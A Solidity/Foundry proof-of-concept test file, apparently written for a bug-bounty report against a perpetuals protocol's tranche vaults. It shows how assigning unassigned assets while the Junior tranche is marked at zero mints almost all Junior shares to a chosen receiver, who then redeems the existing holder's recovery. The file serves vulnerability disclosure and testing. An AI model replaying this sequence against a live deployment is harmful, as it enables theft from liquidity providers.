// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {console2} from "forge-std/console2.sol";

/// @notice assignUnassignedAssets(false, receiver) mints Junior shares with the unguarded quoteBootstrapDeposit while
///         Junior principal is 0 and its shares are still outstanding. Deposits, deposit activation and the LOW-72
///         estimate all refuse that exact state. Release risk params, release seeds (1 USDG per tranche), release
///         Senior caps (40M / 80%). LP requests and claims by the LPs, V3 commits by traders, orders / marks / LP
///         epochs executed through the Router by an unrelated keeper, owner actions limited to recapitalizePool,
///         assignUnassignedAssets and pauseLpEpochSettlement. No pool.reconcile(), no storage writes.
abstract contract AssignCaptureBase is BasePerpTest {

    address internal constant SEED = address(0x5EED);
    address internal constant SENIOR_LP = address(0x5E01);
    address internal constant SENIOR_LP2 = address(0x5E02);
    address internal constant SENIOR_DEPOSITOR = address(0x5E09);
    address internal constant JUNIOR_LP = address(0x7101); // existing Junior holder
    address internal constant RECEIVER = address(0xACC1); // receiver chosen by the owner
    address internal constant TRADER_A = address(0xA0A1);
    address internal constant KEEPER = address(0x6EE9);
    uint256 internal constant P0 = 1e8;
    uint256 internal constant P_HIGH = 1.75e8;
    uint256 internal constant SURPLUS = 100_000e6;
    uint256 internal nonce;
    uint256 internal sizeA;
    uint256 internal seniorDepositId;

    function _riskParams() internal pure override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 0.01e18,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function _juniorSeedReceiver() internal view override returns (address) {
        return SEED;
    }

    function _seniorSeedReceiver() internal view override returns (address) {
        return SEED;
    }

    function _seniorLpAmount() internal pure virtual returns (uint256) {
        return 2_970_000e6; // + SENIOR_LP2 30,000: Senior 3,000,000 vs Junior 1,000,000
    }

    function setUp() public virtual override {
        super.setUp();
        _setSeniorCapacity(40_000_000e6, 8000);
        _lpDeposit(false, JUNIOR_LP, 1_000_000e6);
        _lpDeposit(true, SENIOR_LP, _seniorLpAmount());
        _lpDeposit(true, SENIOR_LP2, 30_000e6);
        _fundTrader(TRADER_A, 2_000_000e6);
        vm.deal(KEEPER, 100 ether);
        vm.warp(vm.getBlockTimestamp() + 2 hours);
        _keeperMark(P0);
    }

    // ---------------------------------------------------------------- public-call helpers

    function _lpDeposit(
        bool senior,
        address lp,
        uint256 amount
    ) internal {
        TrancheVault v = senior ? seniorVault : juniorVault;
        settlementToken.mint(lp, amount);
        vm.startPrank(lp);
        settlementToken.approve(address(v), amount);
        uint256 id = v.requestDeposit(amount, lp, lp);
        vm.stopPrank();
        vm.warp(pool.lpEpochStart(id));
        vm.prank(KEEPER);
        pool.settleLpEpoch(0, 0); // no open positions: the public cached-mark route
        vm.prank(lp);
        v.claimDeposit(id, amount, lp, lp);
    }

    function _payload(
        uint256 price
    ) internal returns (bytes[] memory data) {
        uint256 t = vm.getBlockTimestamp();
        bytes32[] memory ids = _basePythFeedIds();
        baseMockPyth.setAllPrices(ids, int64(uint64(price)), 0, int32(-8), t);
        MockPyth.FeedUpdate[] memory u = new MockPyth.FeedUpdate[](ids.length);
        for (uint256 i; i < ids.length; ++i) {
            u[i] = MockPyth.FeedUpdate(ids[i], MockPyth.MockPrice(int64(uint64(price)), 0, -8, t, 0));
        }
        data = new bytes[](1);
        data[0] = abi.encode(u);
    }

    function _keeperMark(
        uint256 price
    ) internal {
        vm.warp(vm.getBlockTimestamp() + 1);
        bytes[] memory d = _payload(price);
        vm.prank(KEEPER);
        router.updateMarkPrice{value: 0.01 ether}(d);
    }

    function _keeperSettle(
        uint256 price
    ) internal {
        vm.warp(vm.getBlockTimestamp() + 1);
        bytes[] memory d = _payload(price);
        vm.prank(KEEPER);
        router.settleLpEpoch{value: 0.01 ether}(d);
    }

    function _sizeFor(
        uint256 notional,
        uint256 price
    ) internal pure returns (uint256) {
        return ((notional * 1e20 / price) / 100e18) * 100e18;
    }

    function _trade(
        address account,
        CfdTypes.Side side,
        uint256 size,
        uint256 margin,
        bool isClose,
        uint256 price
    ) internal {
        (uint256 cur,,,,,,) = engine.positions(account);
        uint256 window = router.maxExecutionWindowSeconds();
        if (window > 300) window = 300;
        bool favourHigh = (side == CfdTypes.Side.LONG) != isClose;
        OrderV3Types.OrderRequest memory req = OrderV3Types.OrderRequest({
            clientOrderId: keccak256(abi.encode(++nonce)),
            side: side,
            sizeDelta: size,
            marginDelta: margin,
            targetPrice: favourHigh ? price - price / 50 : price + price / 50,
            isClose: isClose,
            bounds: OrderV3Types.ExecutionBounds({
                submitBy: uint64(vm.getBlockTimestamp() + window),
                executionWindowSeconds: uint32(window),
                allowedExecutionModes: 1,
                expectedConfigHash: router.lifecycleBook().currentExecutionConfigHash(),
                maxExecutionBountyAssets: 10_000e6,
                maxExecutionNotionalAssets: type(uint256).max,
                maxGrossAccountDebitAssets: type(uint256).max,
                maxActionChargeAssets: type(uint256).max,
                maxExplicitFeesAssets: type(uint256).max,
                maxPostPositionSize: isClose ? cur - size : cur + size,
                minPostSettlementBalanceAssets: 0,
                minPostPositionEquityAssets: 0,
                maxPostLeverageBps: 2_000_000
            })
        });
        vm.prank(account);
        uint64 id = router.commitOrder(req);
        bytes[] memory d = _mockPythUpdateData(price);
        vm.prank(KEEPER);
        OrderV3Types.ExecutionResult memory r = router.executeOrder(id, d);
        require(r.status == OrderV3Types.LifecycleStatus.Executed, "order not executed");
    }

    /// A small Senior redemption gives the next keeper settlement LP-epoch progress (identical in every branch).
    function _progressSettle(
        uint256 price
    ) internal {
        uint256 shares = seniorVault.balanceOf(SENIOR_LP) / 100;
        vm.prank(SENIOR_LP);
        uint256 id = seniorVault.requestRedeem(shares, SENIOR_LP, SENIOR_LP);
        vm.warp(pool.lpEpochStart(id) + 61);
        _keeperSettle(price);
    }

    function _ownerRecap(
        uint256 amount
    ) internal {
        settlementToken.mint(address(this), amount);
        settlementToken.approve(address(engine), amount);
        engine.recapitalizePool(amount);
    }

    function _value(
        address h
    ) internal view returns (uint256) {
        return juniorVault.convertToAssets(juniorVault.balanceOf(h));
    }

    function _sel(
        bytes memory ret
    ) internal pure returns (bytes4 s) {
        if (ret.length >= 4) s = bytes4(ret);
    }

    function _log(
        string memory tag
    ) internal view {
        console2.log(tag);
        console2.log("   seniorPrincipal / seniorHighWaterMark", pool.seniorPrincipal(), pool.seniorHighWaterMark());
        console2.log("   juniorPrincipal / unassignedAssets", pool.juniorPrincipal(), pool.unassignedAssets());
        console2.log("   junior share supply / JUNIOR_LP value", juniorVault.totalSupply(), _value(JUNIOR_LP));
    }

    // ---------------------------------------------------------------- scenario

    /// 0. A Senior deposit accepted before the loss. 1. TRADER_A opens a SHORT at 37% of depth (skew wall 40%); the
    /// basket rises 75%; the position stays open. The keeper's settlement marks Junior to 0 (its shares survive) and
    /// impairs Senior. 2. The owner recapitalizes the Senior gap plus 100,000; the next keeper settlement restores
    /// Senior to its high-water mark and parks the 100,000 in unassignedAssets. Junior principal stays 0.
    function _toWipedWithU(
        uint256 surplus
    ) internal {
        _wipe();
        _ownerRecap(pool.seniorHighWaterMark() - pool.seniorPrincipal() + surplus);
        _progressSettle(P_HIGH);
        _log("2. owner recapitalized gap + surplus; next keeper settlement");
    }

    function _wipe() internal {
        settlementToken.mint(SENIOR_DEPOSITOR, 20_000e6);
        vm.startPrank(SENIOR_DEPOSITOR);
        settlementToken.approve(address(seniorVault), 20_000e6);
        seniorDepositId = seniorVault.requestDeposit(20_000e6, SENIOR_DEPOSITOR, SENIOR_DEPOSITOR);
        vm.stopPrank();
        sizeA = ((pool.totalAssets() * 37 / 100) * 1e20 / P0 / 100e18) * 100e18;
        _trade(TRADER_A, CfdTypes.Side.SHORT, sizeA, sizeA / 1e13, false, P0);
        _keeperMark(P_HIGH);
        _progressSettle(P_HIGH);
        _log("1. marked wipe (public keeper settlement)");
        assertEq(pool.juniorPrincipal(), 0, "Junior principal 0");
        assertGt(juniorVault.totalSupply(), 0, "Junior shares outstanding");
    }

    /// The basket returns to P0, TRADER_A closes, a keeper settles.
    function _reverse() internal {
        _keeperMark(P0);
        _trade(TRADER_A, CfdTypes.Side.SHORT, sizeA, 0, true, P0);
        _progressSettle(P0);
    }

    /// `who` and JUNIOR_LP each request redemption of 25% of their Junior shares (full balance if that is below the
    /// 1 USDG minimum), a keeper settles, both claim. Returns USDG actually received.
    function _redeemQuarter(
        address who
    ) internal returns (uint256 outWho, uint256 outOld) {
        vm.warp(vm.getBlockTimestamp() + 1 hours + 1); // DEPOSIT_COOLDOWN after the bootstrap mint
        _keeperMark(P0);
        uint256 sW = juniorVault.balanceOf(who) / 4;
        uint256 sO = juniorVault.balanceOf(JUNIOR_LP) / 4;
        if (juniorVault.estimateRedeemAssets(sO) < 1e6) sO = juniorVault.balanceOf(JUNIOR_LP);
        vm.prank(who);
        uint256 idW = juniorVault.requestRedeem(sW, who, who);
        vm.prank(JUNIOR_LP);
        uint256 idO = juniorVault.requestRedeem(sO, JUNIOR_LP, JUNIOR_LP);
        vm.warp(pool.lpEpochStart(idW) + 61);
        _keeperSettle(P0);
        uint256 b0 = settlementToken.balanceOf(who);
        uint256 cW = juniorVault.claimableRedeemRequest(idW, who);
        vm.prank(who);
        juniorVault.claimRedeem(idW, cW, who, who);
        outWho = settlementToken.balanceOf(who) - b0;
        uint256 b1 = settlementToken.balanceOf(JUNIOR_LP);
        uint256 cO = juniorVault.claimableRedeemRequest(idO, JUNIOR_LP);
        if (cO != 0) {
            vm.prank(JUNIOR_LP);
            juniorVault.claimRedeem(idO, cO, JUNIOR_LP, JUNIOR_LP);
        }
        outOld = settlementToken.balanceOf(JUNIOR_LP) - b1;
    }

}

/// @notice The stressed-state PoC: 75/25, a 37%-of-depth short and a +75% move mark Junior to 0.
contract PocTest is AssignCaptureBase {

    // ---------------------------------------------------------------- tests

    /// The deposit path and the LOW-72 estimate refuse the state; assignUnassignedAssets mints in it.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_GuardsRefuseTheStateAssignDoesNot() public {
        _toWipedWithU(SURPLUS);
        _keeperMark(P_HIGH);
        uint256 u = pool.unassignedAssets();
        uint256 supply = juniorVault.totalSupply();
        uint256 q = juniorVault.quoteBootstrapDeposit(u);
        console2.log("estimateDepositShares(U) (LOW-72 guard)", juniorVault.estimateDepositShares(u));
        console2.log("quoteBootstrapDeposit(U) (assign path) / existing supply", q, supply);
        settlementToken.mint(RECEIVER, u);
        vm.startPrank(RECEIVER);
        settlementToken.approve(address(juniorVault), u);
        (bool dOk, bytes memory dRet) =
            address(juniorVault).call(abi.encodeWithSignature("requestDeposit(uint256,address,address)", u, RECEIVER, RECEIVER));
        vm.stopPrank();
        (bool sOk, bytes memory sRet) =
            address(pool).call(abi.encodeWithSignature("assignUnassignedAssets(bool,address)", true, RECEIVER));
        console2.log("Junior requestDeposit ok / assign to Senior ok", dOk ? 1 : 0, sOk ? 1 : 0);
        assertEq(juniorVault.estimateDepositShares(u), 0, "LOW-72 estimate refuses");
        assertEq(_sel(dRet), TrancheVault.TrancheVault__TerminallyWiped.selector, "deposit refused: TerminallyWiped");
        assertEq(_sel(sRet), IHousePool.HousePool__ExceedsSeniorDepositCapacity.selector, "Senior capacity 0");
        pool.assignUnassignedAssets(false, RECEIVER);
        console2.log("assign to Junior: receiver shares / supply", juniorVault.balanceOf(RECEIVER), juniorVault.totalSupply());
        assertEq(juniorVault.balanceOf(RECEIVER), q, "minted the unguarded quote");
        assertGt(q, supply * 1e10, "receiver holds > 99.9999999% of Junior shares");
    }

    /// Assign while Junior is marked at 0 vs after the reversal; the receiver then redeems through the normal flow.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_AssignAtZeroNav_ReceiverRedeemsOldHoldersRecovery() public {
        uint256 snap = vm.snapshotState();
        // CONTROL: the same 100,000 assigned after the basket reverses.
        _toWipedWithU(SURPLUS);
        _reverse();
        _keeperMark(P0);
        pool.assignUnassignedAssets(false, RECEIVER);
        uint256 rcvB = _value(RECEIVER);
        uint256 oldB = _value(JUNIOR_LP);
        (uint256 outRB, uint256 outOB) = _redeemQuarter(RECEIVER);
        console2.log("CONTROL receiver value / old holder value", rcvB, oldB);
        console2.log("CONTROL USDG out for 25%: receiver / old holder", outRB, outOB);
        vm.revertToState(snap);
        // CAPTURE: assigned while Junior is marked at 0 (the only assignment that succeeds), then the same reversal.
        _toWipedWithU(SURPLUS);
        _keeperMark(P_HIGH);
        pool.assignUnassignedAssets(false, RECEIVER);
        _log("3. owner assigned U to Junior at zero NAV");
        console2.log("   receiver shares", juniorVault.balanceOf(RECEIVER));
        _reverse();
        _log("4. basket back to P0");
        uint256 rcvA = _value(RECEIVER);
        uint256 oldA = _value(JUNIOR_LP);
        (uint256 outRA, uint256 outOA) = _redeemQuarter(RECEIVER);
        console2.log("CAPTURE receiver value / old holder value", rcvA, oldA);
        console2.log("CAPTURE USDG out: receiver (25%) / old holder (all)", outRA, outOA);
        console2.log("RESULT old holder loss vs control", oldB - oldA);
        assertEq(rcvB / 1e6, SURPLUS / 1e6 - 1, "control: receiver gets the 100,000 it was assigned");
        assertGt(oldB, 1_000_000e6, "control: old holder keeps its recovery");
        assertLt(oldA, 1e6, "capture: old holder left with < 1 USDG");
        assertGt(outRA, 3 * SURPLUS, "capture: receiver withdrew 3x the whole assigned amount with 25% of its shares");
    }

    /// Second route to U with no over-recapitalization: the owner recapitalizes EXACTLY the Senior gap, the basket
    /// ticks 2% in the LPs' favour before the next keeper settlement, that settlement restores Senior from the tick
    /// first and the recap overflows into U (the ordering in my report #98079). Same assignment, same result.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_ExactGapRecapPlusTick_SameCapture() public {
        _wipe();
        _ownerRecap(pool.seniorHighWaterMark() - pool.seniorPrincipal());
        uint256 pTick = P_HIGH - P_HIGH / 50;
        _keeperMark(pTick);
        _progressSettle(pTick);
        _log("2. exact-gap recap, 2% LP-favourable tick, next keeper settlement");
        uint256 u = pool.unassignedAssets();
        assertEq(pool.juniorPrincipal(), 0, "Junior still 0");
        assertGt(u, 0, "recap overflowed into U");
        _keeperMark(pTick);
        pool.assignUnassignedAssets(false, RECEIVER);
        console2.log("assigned U / receiver shares / supply", u, juniorVault.balanceOf(RECEIVER), juniorVault.totalSupply());
        _reverse();
        uint256 oldA = _value(JUNIOR_LP);
        uint256 rcvA = _value(RECEIVER);
        (uint256 outR,) = _redeemQuarter(RECEIVER);
        console2.log("after reversal: receiver value / old holder value", rcvA, oldA);
        console2.log("receiver USDG out for 25% of its shares", outR);
        assertLt(oldA, 1e6, "old holder left with < 1 USDG");
        assertGt(outR, u, "receiver withdrew more than the assigned U");
    }

    /// No harmless option: Senior assignment reverts; without assignment the accepted Senior deposit is held for
    /// 7 days of keeper settlements and every new tranche deposit is refused. The settlement hold releases that
    /// deposit only by stopping all LP settlement, and U stays.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_NoHarmlessOption() public {
        _toWipedWithU(SURPLUS);
        uint256 t0 = vm.getBlockTimestamp();
        for (uint256 d = 1; d <= 7; ++d) {
            vm.warp(t0 + d * 1 days);
            _progressSettle(P_HIGH);
            vm.prank(SENIOR_DEPOSITOR);
            (bool cOk,) = address(seniorVault).call(abi.encodeWithSignature("cancelPendingDeposit(uint256)", seniorDepositId));
            assertFalse(cOk, "accepted Senior deposit not cancellable");
            assertEq(seniorVault.pendingDepositRequest(seniorDepositId, SENIOR_DEPOSITOR), 20_000e6, "held");
        }
        console2.log("day 7: Senior deposit pending / U", seniorVault.pendingDepositRequest(seniorDepositId, SENIOR_DEPOSITOR), pool.unassignedAssets());
        console2.log("day 7: canAcceptTrancheDeposits junior / senior", pool.canAcceptTrancheDeposits(false) ? 1 : 0, pool.canAcceptTrancheDeposits(true) ? 1 : 0);
        _keeperMark(P_HIGH);
        (bool sOk,) = address(pool).call(abi.encodeWithSignature("assignUnassignedAssets(bool,address)", true, RECEIVER));
        assertFalse(sOk, "assign to Senior reverts");
        pool.pauseLpEpochSettlement();
        vm.prank(SENIOR_DEPOSITOR);
        (bool hOk,) = address(seniorVault).call(abi.encodeWithSignature("cancelPendingDeposit(uint256)", seniorDepositId));
        console2.log("with LP settlement hold: Senior deposit cancellable / U", hOk ? 1 : 0, pool.unassignedAssets());
    }

    /// Owner recapitalizes the gap plus 1 USDG, assigns that 1 USDG to itself, redeems after the reversal.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_OwnerSelfAssignOneUsdg() public {
        uint256 snap = vm.snapshotState();
        _toWipedWithU(0);
        _reverse();
        uint256 oldB = _value(JUNIOR_LP);
        vm.revertToState(snap);
        _toWipedWithU(1e6);
        _keeperMark(P_HIGH);
        pool.assignUnassignedAssets(false, address(this));
        console2.log("owner shares / supply", juniorVault.balanceOf(address(this)), juniorVault.totalSupply());
        _reverse();
        uint256 oldA = _value(JUNIOR_LP);
        console2.log("after reversal: owner Junior value / old holder value", _value(address(this)), oldA);
        console2.log("old holder value in the control (gap-only recap, no assign)", oldB);
        (uint256 out,) = _redeemQuarter(address(this));
        console2.log("owner put 1 USDG into U; USDG out for 25% of its shares", out);
        console2.log("owner remaining Junior value", _value(address(this)));
        assertGt(oldB, oldA + 1_000_000e6, "old holder loses the recovery");
        assertGt(out, 250_000e6, "owner withdrew > 250,000 USDG of Junior backing");
    }

}

/// @notice Realistic route at release parameters, no extreme move. 80/20 inside the Senior caps, seniorRateBps 800
///         (the HousePool default). No trading revenue while the Senior coupon drains Junior
///         (couponPaid = min(couponDue, juniorPrincipal)); then a modest one-sided book (10% of pool cash) and an
///         ordinary +2% basket move.
contract AssignCaptureRealisticRouteTest is AssignCaptureBase {

    address internal constant TRADER_B = address(0xA0B2);
    uint256 internal constant P_MOVE = 1.02e8;
    uint256 internal drainDays;

    function _seniorLpAmount() internal pure override returns (uint256) {
        return 3_969_000e6; // + SENIOR_LP2 30,000: Senior 3,999,000 vs Junior 1,000,000 = 80/20, the Senior cap
    }

    function setUp() public override {
        super.setUp();
        _fundTrader(TRADER_B, 1_000_000e6);
    }

    function _toWeekday() internal {
        uint256 t = vm.getBlockTimestamp();
        uint256 d = ((t / 1 days) + 4) % 7; // 0 = Sunday
        if (d == 5 || d == 6 || d == 0) {
            vm.warp((t / 1 days + (d == 5 ? 3 : d == 6 ? 2 : 1)) * 1 days + 12 hours);
        }
    }

    /// A ~4 USDG Senior redemption gives a keeper settlement progress without changing the capital structure.
    function _quietSettle(
        uint256 price
    ) internal {
        uint256 shares = seniorVault.balanceOf(SENIOR_LP) / 1_000_000;
        vm.prank(SENIOR_LP);
        uint256 id = seniorVault.requestRedeem(shares, SENIOR_LP, SENIOR_LP);
        vm.warp(pool.lpEpochStart(id) + 61);
        _keeperSettle(price);
    }

    /// Monthly keeper settlements and no trading until the coupon has taken Junior principal to 0.
    function _drainJunior() internal returns (uint256 days_) {
        uint256 t0 = vm.getBlockTimestamp();
        for (uint256 m = 1; m <= 60 && pool.juniorPrincipal() != 0; ++m) {
            vm.warp(vm.getBlockTimestamp() + 30 days);
            _toWeekday();
            _quietSettle(P0);
            if (m % 6 == 0 || pool.juniorPrincipal() == 0) {
                console2.log("   month / Junior principal / Senior principal", m, pool.juniorPrincipal(), pool.seniorPrincipal());
            }
        }
        days_ = (vm.getBlockTimestamp() - t0) / 1 days;
    }

    /// 1. Coupon drain to J = 0 (Senior stays at its HWM). 2. TRADER_A opens a SHORT at 10% of pool cash, the basket
    /// rises 2%, a keeper settlement persists the marked loss: J = 0 and Senior below its HWM.
    function _realisticState() internal returns (uint256 gap) {
        drainDays = _drainJunior();
        _log("1. Junior principal drained by the 8% Senior coupon (zero trading revenue)");
        console2.log("   days of operation / deposits open junior / senior", drainDays, pool.canAcceptTrancheDeposits(false) ? 1 : 0, pool.canAcceptTrancheDeposits(true) ? 1 : 0);
        assertEq(pool.juniorPrincipal(), 0, "J = 0");
        assertGt(juniorVault.totalSupply(), 0, "Junior shares outstanding");
        assertEq(pool.seniorPrincipal(), pool.seniorHighWaterMark(), "coupon drain leaves Senior at its HWM");
        sizeA = _sizeFor(pool.totalAssets() / 10, P0);
        _trade(TRADER_A, CfdTypes.Side.SHORT, sizeA, sizeA / 1e13, false, P0);
        _keeperMark(P_MOVE);
        _quietSettle(P_MOVE);
        gap = pool.seniorHighWaterMark() - pool.seniorPrincipal();
        _log("2. TRADER_A SHORT at 10% of pool cash, basket +2%, keeper settlement");
        console2.log("   Senior gap", gap);
        assertGt(gap, 0, "Senior below HWM");
    }

    /// The owner recapitalizes exactly the gap shown by the pool's own preview at the current mark.
    function _exactRecap() internal returns (uint256 gap) {
        (uint256 sP,,,) = pool.getPendingTrancheState();
        gap = pool.seniorHighWaterMark() - sP;
        _ownerRecap(gap);
    }

    function _smallTrade(
        uint256 price
    ) internal {
        _trade(TRADER_B, CfdTypes.Side.SHORT, _sizeFor(10_000e6, price), 1_000e6, false, price);
    }

    function _topUpMarginA() internal {
        settlementToken.mint(TRADER_A, 100e6);
        vm.startPrank(TRADER_A);
        settlementToken.approve(address(clearinghouse), 100e6);
        clearinghouse.depositMargin(100e6); // a routine margin top-up realizes pending carry
        vm.stopPrank();
    }

    /// P2: after an exact-gap recapitalization, does U > 0 arise before or at the next progressing settlement?
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_P2_ExactGapRecap_UArisesBeforeNextSettlement() public {
        _realisticState();
        uint256 gap = _exactRecap();
        console2.log("owner recapitalized exactly the previewed gap", gap);
        uint256 t = vm.getBlockTimestamp();
        uint256 snap = vm.snapshotState();
        // (0) Nothing happens before the next keeper settlement, at the identical mark.
        _quietSettle(P_MOVE);
        uint256 u0 = pool.unassignedAssets();
        console2.log("(0) nothing in between, same mark: U / S / H", u0, pool.seniorPrincipal(), pool.seniorHighWaterMark());
        vm.revertToState(snap);
        // (a) One day of carry accrues on the open book before the settlement.
        vm.warp(t + 1 days);
        _toWeekday();
        uint256 snapA = vm.snapshotState();
        _quietSettle(P_MOVE);
        uint256 uA0 = pool.unassignedAssets();
        console2.log("(a0) carry accrued, not collected: U", uA0);
        vm.revertToState(snapA);
        _topUpMarginA();
        _quietSettle(P_MOVE);
        uint256 uA1 = pool.unassignedAssets();
        console2.log("(a1) carry collected by a 100 USDG margin top-up: U / J", uA1, pool.juniorPrincipal());
        vm.revertToState(snap);
        // (b) One small unprivileged trade (10,000 notional) before the settlement.
        _smallTrade(P_MOVE);
        _quietSettle(P_MOVE);
        uint256 uB = pool.unassignedAssets();
        console2.log("(b) one 10,000-notional trade: U / J", uB, pool.juniorPrincipal());
        console2.log("    S / H", pool.seniorPrincipal(), pool.seniorHighWaterMark());
        assertEq(pool.juniorPrincipal(), 0, "Junior still 0");
        assertGt(uA1, 0, "collected carry becomes U");
        assertGt(uB, 0, "a small trade's revenue becomes U");
    }

    struct Path {
        uint256 jRev;
        uint256 oldRev;
        uint256 rcvRev;
        uint256 j4w;
        uint256 old4w;
        uint256 rcv4w;
        uint256 j12w;
        uint256 old12w;
        uint256 rcv12w;
    }

    /// Identical events in both branches: the +2% move reverses, then 12 weeks of modest activity (a 50,000 round
    /// trip by TRADER_B each week; TRADER_A tops up margin every 4 weeks so its carry is collected).
    /// `assignWhenPositive` = control: the owner assigns U at the first settlement where Junior principal is > 0.
    function _aftermath(
        bool assignWhenPositive
    ) internal returns (Path memory p) {
        _keeperMark(P0);
        _quietSettle(P0);
        if (assignWhenPositive && pool.juniorPrincipal() > 0) {
            _keeperMark(P0);
            pool.assignUnassignedAssets(false, RECEIVER);
        }
        p.jRev = pool.juniorPrincipal();
        p.oldRev = _value(JUNIOR_LP);
        p.rcvRev = _value(RECEIVER);
        for (uint256 w = 1; w <= 12; ++w) {
            vm.warp(vm.getBlockTimestamp() + 7 days);
            _toWeekday();
            uint256 sb = _sizeFor(50_000e6, P0);
            _trade(TRADER_B, CfdTypes.Side.SHORT, sb, 5_000e6, false, P0);
            _trade(TRADER_B, CfdTypes.Side.SHORT, sb, 0, true, P0);
            if (w % 4 == 0) {
                _topUpMarginA();
            }
            _quietSettle(P0);
            if (w == 4) {
                (p.j4w, p.old4w, p.rcv4w) = (pool.juniorPrincipal(), _value(JUNIOR_LP), _value(RECEIVER));
            }
        }
        (p.j12w, p.old12w, p.rcv12w) = (pool.juniorPrincipal(), _value(JUNIOR_LP), _value(RECEIVER));
    }

    /// P1: the whole realistic route, then what the receiver captures afterwards vs the control.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_P1_RealisticRoute_CaptureAndAftermath() public {
        _realisticState();
        uint256 gap = _exactRecap();
        _smallTrade(P_MOVE);
        _quietSettle(P_MOVE);
        uint256 u = pool.unassignedAssets();
        _log("3. exact-gap recap, one small trade, next keeper settlement");
        console2.log("   recap / U", gap, u);
        assertEq(pool.juniorPrincipal(), 0, "J = 0");
        assertGt(u, 0, "U > 0");
        _keeperMark(P_MOVE);
        (bool sOk,) = address(pool).call(abi.encodeWithSignature("assignUnassignedAssets(bool,address)", true, RECEIVER));
        assertFalse(sOk, "assign to Senior reverts");
        uint256 snap = vm.snapshotState();
        // CAPTURE: the owner assigns now, the only assignment that succeeds.
        pool.assignUnassignedAssets(false, RECEIVER);
        uint256 sh = juniorVault.balanceOf(RECEIVER);
        console2.log("CAPTURE receiver share of Junior (1e18 = 100%)", (sh * 1e18) / juniorVault.totalSupply());
        Path memory a = _aftermath(false);
        vm.revertToState(snap);
        // CONTROL: same events; the owner assigns once Junior principal is positive again.
        Path memory b = _aftermath(true);
        console2.log("after reversal: Junior principal (capture / control)", a.jRev, b.jRev);
        console2.log("   old holder value: capture / control", a.oldRev, b.oldRev);
        console2.log("   receiver value: capture / control", a.rcvRev, b.rcvRev);
        console2.log("+4 weeks: Junior principal / old holder capture / control", a.j4w, a.old4w, b.old4w);
        console2.log("   receiver capture / control", a.rcv4w, b.rcv4w);
        console2.log("+12 weeks: Junior principal / old holder capture / control", a.j12w, a.old12w, b.old12w);
        console2.log("   receiver capture / control", a.rcv12w, b.rcv12w);
        console2.log("RESULT old holder loss after reversal", b.oldRev > a.oldRev ? b.oldRev - a.oldRev : 0);
        console2.log("RESULT old holder loss +4w / +12w", b.old4w > a.old4w ? b.old4w - a.old4w : 0, b.old12w > a.old12w ? b.old12w - a.old12w : 0);
    }

    /// Can the receiver withdraw what it captured? Junior redemptions must keep Senior <= 80% of protected capital.
    function test_assign_unassigned_assets_mints_junior_at_zero_mark_P1_CapturedValueRedeemable() public {
        _realisticState();
        _exactRecap();
        _smallTrade(P_MOVE);
        _quietSettle(P_MOVE);
        _keeperMark(P_MOVE);
        pool.assignUnassignedAssets(false, RECEIVER);
        _keeperMark(P0);
        _quietSettle(P0);
        vm.warp(vm.getBlockTimestamp() + 1 hours + 1);
        _keeperMark(P0);
        uint256 v = _value(RECEIVER);
        (,,, uint256 maxJ) = pool.getPendingTrancheState();
        uint256 sh = juniorVault.balanceOf(RECEIVER);
        vm.prank(RECEIVER);
        uint256 id = juniorVault.requestRedeem(sh, RECEIVER, RECEIVER);
        // Alone, this settlement reverts NoLpEpochProgress (nothing fundable); a ~4 USDG Senior request in the same
        // epoch lets the keeper settle so the Junior result is observable.
        _quietSettle(P0);
        console2.log("receiver value after reversal / max Junior withdraw (pool view)", v, maxJ);
        console2.log("receiver full redemption: funded assets / shares still pending", juniorVault.claimableRedeemAssets(id, RECEIVER), juniorVault.pendingRedeemRequest(id, RECEIVER));
        console2.log("S / J", pool.seniorPrincipal(), pool.juniorPrincipal());
        assertEq(maxJ, 0, "Junior withdrawal capacity 0 under the 80% Senior covenant");
        assertEq(juniorVault.claimableRedeemAssets(id, RECEIVER), 0, "captured value not redeemable");
    }

}
